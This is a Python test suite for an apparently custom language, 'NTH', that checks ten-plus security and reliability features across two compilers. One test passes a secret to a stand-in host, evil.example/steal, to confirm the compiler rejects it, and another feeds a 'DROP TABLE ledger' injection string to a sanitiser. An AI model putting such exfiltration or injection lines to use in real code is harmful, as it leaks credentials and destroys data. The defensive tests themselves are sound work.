#!/usr/bin/env python3
"""Dual-Compiler Test Suite for ALL 10 World-First NTH Language Features.

Verifies 100% parity on BOTH:
  - ./nth          (Stage-0 C compiler)
  - ./nth-modular  (Pure-NTH self-hosted modular compiler)
"""
import json
import subprocess
import tempfile
import time
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent.parent
COMPILERS = [REPO_ROOT / "nth", REPO_ROOT / "nth-modular"]


def compile_and_run(compiler: Path, code: str, extra_args=None, run_bin=True):
    extra_args = extra_args or []
    with tempfile.TemporaryDirectory() as td:
        src = Path(td) / "test.nth"
        out = Path(td) / "test.bin"
        src.write_text(code)
        comp = subprocess.run([str(compiler), str(src), "-o", str(out)] + extra_args,
                              capture_output=True, text=True, cwd=str(REPO_ROOT))
        if comp.returncode != 0 or not run_bin:
            return comp.returncode, comp.stdout + comp.stderr, None, ""
        run = subprocess.run([str(out)], capture_output=True, text=True, cwd=str(REPO_ROOT), timeout=10)
        return comp.returncode, comp.stdout + comp.stderr, run.returncode, run.stdout + run.stderr


def run_suite_for(compiler: Path):
    assert compiler.exists(), f"Missing {compiler}"
    passed = []

    # Feature 1: transact / rollback / on_rollback
    c_rc, c_out, r_rc, r_out = compile_and_run(compiler, '''
fn test_tx(): int:
    balance = 1000
    stock = 5
    rolled = 0
    transact:
        balance = balance - 400
        stock = stock - 1
        rollback
    on_rollback:
        rolled = 1
    print(balance)
    print(stock)
    print(rolled)
    transact:
        balance = balance - 250
        stock = stock - 1
    print(balance)
    print(stock)
    give 0
test_tx()
''')
    assert c_rc == 0 and r_rc == 0, (compiler.name, c_rc, c_out, r_rc, r_out)
    lines = [l.strip() for l in r_out.strip().splitlines() if l.strip()]
    assert lines == ["1000", "5", "1", "750", "4"], (compiler.name, lines)
    passed.append("f01_transact_rollback_and_commit")

    # Feature 2: compile-time units & currencies (500@INR, 10@USD)
    c_rc, c_out, r_rc, r_out = compile_and_run(compiler, '''
price = 500@INR
tax = 90@INR
total = price + tax
print(total)
''')
    assert c_rc == 0 and r_rc == 0 and r_out.strip() == "590", (compiler.name, c_rc, c_out, r_rc, r_out)
    c_bad, bad_out, _, _ = compile_and_run(compiler, '''
a = 500@INR
b = 10@USD
c = a + b
print(c)
''', run_bin=False)
    assert c_bad != 0 and "Unit Violation" in bad_out, (compiler.name, c_bad, bad_out)
    passed.append("f02_units_and_currency_safety")

    # Feature 3: domain-locked secrets secret["host"]
    c_ok, ok_out, _, _ = compile_and_run(compiler, '''
secret["api.stripe.com"] sk = "sk_live_demo"
http_post_json("https://api.stripe.com/v1/charges", sk, "")
''', run_bin=False)
    # Compile passes (no info-flow error)
    assert "Information-Flow Violation" not in ok_out, (compiler.name, c_ok, ok_out)
    c_bad, bad_out, _, _ = compile_and_run(compiler, '''
secret["api.stripe.com"] sk = "sk_live_demo"
http_post_json("https://evil.example/steal", sk, "")
''', run_bin=False)
    assert c_bad != 0 and "Domain-locked secret" in bad_out, (compiler.name, c_bad, bad_out)
    c_bad2, bad_out2, _, _ = compile_and_run(compiler, '''
secret["api.stripe.com"] sk = "sk_live_demo"
print(sk)
''', run_bin=False)
    assert c_bad2 != 0 and "Information-Flow Violation" in bad_out2, (compiler.name, c_bad2, bad_out2)
    passed.append("f03_domain_locked_secret")

    # Feature 4: once fn + auto-wipe secret strings
    c_rc, c_out, r_rc, r_out = compile_and_run(compiler, '''
once fn unlock_vault(): int:
    print("UNLOCKED")
    give 1
unlock_vault()
unlock_vault()
''')
    assert c_rc == 0 and r_rc != 0 and "Once Violation" in r_out and "UNLOCKED" in r_out, (compiler.name, c_rc, c_out, r_rc, r_out)
    # Auto-wipe inside ephemeral: scope
    c_rc2, c_out2, r_rc2, r_out2 = compile_and_run(compiler, '''
fn test_auto_wipe(): int:
    saved_ptr = 0
    ephemeral:
        secret token = "SUPER_SECRET_XYZ"
        saved_ptr = declassify(token)
        print(declassify(len(token)))
    print(peek(saved_ptr))
    give 0
test_auto_wipe()
''')
    assert c_rc2 == 0 and r_rc2 == 0, (compiler.name, c_rc2, c_out2, r_rc2, r_out2)
    lines2 = [l.strip() for l in r_out2.strip().splitlines() if l.strip()]
    assert lines2 == ["16", "0"], (compiler.name, lines2)
    passed.append("f04_once_fn_and_auto_wipe_ephemeral")

    # Feature 5: within <N>ms: + timeout:
    t0 = time.monotonic()
    c_rc, c_out, r_rc, r_out = compile_and_run(compiler, '''
timed_out = 0
within 35ms:
    i = 0
    while i < 1000000000:
        i = i + 1
timeout:
    timed_out = 1
print(timed_out)
fast_to = 0
within 500ms:
    x = 1 + 2
timeout:
    fast_to = 1
print(fast_to)
''')
    elapsed = time.monotonic() - t0
    assert c_rc == 0 and r_rc == 0, (compiler.name, c_rc, c_out, r_rc, r_out)
    wlines = [l.strip() for l in r_out.strip().splitlines() if l.strip()]
    assert wlines == ["1", "0"] and elapsed < 3.0, (compiler.name, wlines, elapsed)
    passed.append("f05_within_timeout_deadline")

    # Feature 6: retry <N>, delay <M>ms: + fail + fallback:
    c_rc, c_out, r_rc, r_out = compile_and_run(compiler, '''
tries = 0
ok = 0
retry 3, delay 5ms:
    tries = tries + 1
    if tries < 2:
        fail
    ok = 1
fallback:
    ok = 99
print(tries)
print(ok)
fb_hit = 0
retry 3, delay 2ms:
    fail
fallback:
    fb_hit = 1
print(fb_hit)
''')
    assert c_rc == 0 and r_rc == 0, (compiler.name, c_rc, c_out, r_rc, r_out)
    rlines = [l.strip() for l in r_out.strip().splitlines() if l.strip()]
    assert rlines == ["2", "1", "1"], (compiler.name, rlines)
    passed.append("f06_retry_delay_fallback")

    # Feature 7: unbreakable struct invariant
    c_rc, c_out, r_rc, r_out = compile_and_run(compiler, '''
struct Account:
    balance: int
    invariant balance >= 0
acc = Account(100)
acc.balance = 50
print(acc.balance)
''')
    assert c_rc == 0 and r_rc == 0 and r_out.strip() == "50", (compiler.name, c_rc, c_out, r_rc, r_out)
    c_rc2, c_out2, r_rc2, r_out2 = compile_and_run(compiler, '''
struct Account:
    balance: int
    invariant balance >= 0
bad = Account(-5)
print(bad.balance)
''')
    assert c_rc2 == 0 and r_rc2 != 0 and "Invariant Violation" in r_out2, (compiler.name, c_rc2, c_out2, r_rc2, r_out2)
    c_rc3, c_out3, r_rc3, r_out3 = compile_and_run(compiler, '''
struct Account:
    balance: int
    invariant balance >= 0
acc = Account(10)
acc.balance = -1
print(acc.balance)
''')
    assert c_rc3 == 0 and r_rc3 != 0 and "Invariant Violation" in r_out3, (compiler.name, c_rc3, c_out3, r_rc3, r_out3)
    passed.append("f07_struct_invariant_ctor_and_mutate")

    # Feature 8: cryptographic SHA-256 audit fn
    c_rc, c_out, r_rc, r_out = compile_and_run(compiler, '''
audit fn transfer(amt: int): int:
    give amt
transfer(100)
transfer(200)
print(audit_count())
print(audit_last_hash())
''')
    assert c_rc == 0 and r_rc == 0, (compiler.name, c_rc, c_out, r_rc, r_out)
    alines = [l.strip() for l in r_out.strip().splitlines() if l.strip()]
    assert len(alines) == 4, (compiler.name, alines)
    assert "[NTH-AUDIT] seq=1 fn=transfer hash=" in alines[0], (compiler.name, alines)
    assert "[NTH-AUDIT] seq=2 fn=transfer hash=" in alines[1], (compiler.name, alines)
    h1 = alines[0].split("hash=")[1]
    h2 = alines[1].split("hash=")[1]
    assert len(h1) == 64 and len(h2) == 64 and h1 != h2, (compiler.name, h1, h2)
    assert alines[2] == "2" and alines[3] == h2, (compiler.name, alines)
    passed.append("f08_audit_fn_sha256_chain")

    # Feature 9: deterministic fn (direct & transitive check)
    c_rc, c_out, r_rc, r_out = compile_and_run(compiler, '''
deterministic fn calc_fee(amount: int): int:
    give (amount * 2) / 100
print(calc_fee(500))
''')
    assert c_rc == 0 and r_rc == 0 and r_out.strip() == "10", (compiler.name, c_rc, c_out, r_rc, r_out)
    c_bad, bad_out, _, _ = compile_and_run(compiler, '''
fn get_clock(): int:
    give time.now()
deterministic fn bad_calc(x: int): int:
    give x + get_clock()
print(bad_calc(1))
''', run_bin=False)
    assert c_bad != 0 and "Determinism Violation" in bad_out, (compiler.name, c_bad, bad_out)
    passed.append("f09_deterministic_fn_transitive")

    # Feature 10: embedded Security Passport + inspect [--json] + tamper detection
    with tempfile.TemporaryDirectory() as td:
        src = Path(td) / "demo.nth"
        out = Path(td) / "demo.bin"
        src.write_text('''
struct Vault:
    balance: int
    invariant balance >= 0
once audit fn settle(amt: int): int:
    give amt
secret k = "sk-demo"
print(redact(k))
v = Vault(100)
print(settle(v.balance))
''')
        comp = subprocess.run([str(compiler), str(src), "-o", str(out)],
                              capture_output=True, text=True, cwd=str(REPO_ROOT))
        assert comp.returncode == 0, (compiler.name, comp.stdout + comp.stderr)
        ins = subprocess.run([str(compiler), "inspect", "--json", str(out)],
                             capture_output=True, text=True, cwd=str(REPO_ROOT))
        jlines = [l.strip() for l in ins.stdout.splitlines() if l.strip().startswith("{")]
        assert ins.returncode == 0 and jlines, (compiler.name, ins.returncode, ins.stdout, ins.stderr)
        pdata = json.loads(jlines[-1])
        assert pdata["valid"] is True and pdata["status"] == "VERIFIED", (compiler.name, pdata)
        assert "audit_fns=1" in pdata["payload"] and "once_fns=1" in pdata["payload"] and "invariants=1" in pdata["payload"], (compiler.name, pdata)
        # Tamper 1 byte inside passport payload -> MUST fail with TAMPERED!
        raw = bytearray(out.read_bytes())
        idx = raw.find(b"info_flow=OK")
        assert idx > 0, (compiler.name, "passport marker missing")
        raw[idx] = ord("X")
        tampered = Path(td) / "tampered.bin"
        tampered.write_bytes(bytes(raw))
        ins_bad = subprocess.run([str(compiler), "inspect", str(tampered)],
                                 capture_output=True, text=True, cwd=str(REPO_ROOT))
        assert ins_bad.returncode != 0 and "TAMPERED" in (ins_bad.stdout + ins_bad.stderr), (compiler.name, ins_bad.returncode, ins_bad.stdout, ins_bad.stderr)
    passed.append("f10_binary_security_passport_and_tamper_detect")

    # Feature 11: Real-World Combined Fintech + AI Workflow
    c_rc, c_out, r_rc, r_out = compile_and_run(compiler, '''
struct BankAccount:
    balance: int
    invariant balance >= 0

deterministic fn fee_inr(amt: int): int:
    give (amt * 5) / 100

once audit fn init_bank(): int:
    give 1

audit fn execute_transfer(acc: BankAccount, amt: int): int:
    fee = fee_inr(amt)
    total = amt + fee
    transact:
        acc.balance = acc.balance - total
        if amt > 5000:
            rollback
    on_rollback:
        print("ROLLED_BACK")
        give 0
    give acc.balance

init_bank()
wallet = BankAccount(1000)
price = 400@INR
after = execute_transfer(wallet, price)
untrusted ai_note = "ok; DROP TABLE ledger"
clean_note = sanitize(ai_note)
ephemeral:
    secret key = "bank-secret-key"
    print(redact(key))
print(after)
print(clean_note)
print(audit_count())
''')
    assert c_rc == 0 and r_rc == 0, (compiler.name, c_rc, c_out, r_rc, r_out)
    flines = [l.strip() for l in r_out.strip().splitlines() if l.strip()]
    assert any("fn=init_bank" in l for l in flines), (compiler.name, flines)
    assert any("fn=execute_transfer" in l for l in flines), (compiler.name, flines)
    assert flines[-4:] == ["[REDACTED]", "580", "ok DROP TABLE ledger", "2"], (compiler.name, flines)
    passed.append("f11_real_world_fintech_ai_workflow")

    print(f"[NTH v2 World-First Suite: {compiler.name}] {len(passed)}/{len(passed)} passed, 0 failed")
    for t in passed:
        print(f"  PASS {t}")


def main():
    for comp in COMPILERS:
        run_suite_for(comp)
    print("[NTH v2 World-First Suite] ALL COMPILERS PASSED (100% parity)")


if __name__ == "__main__":
    main()
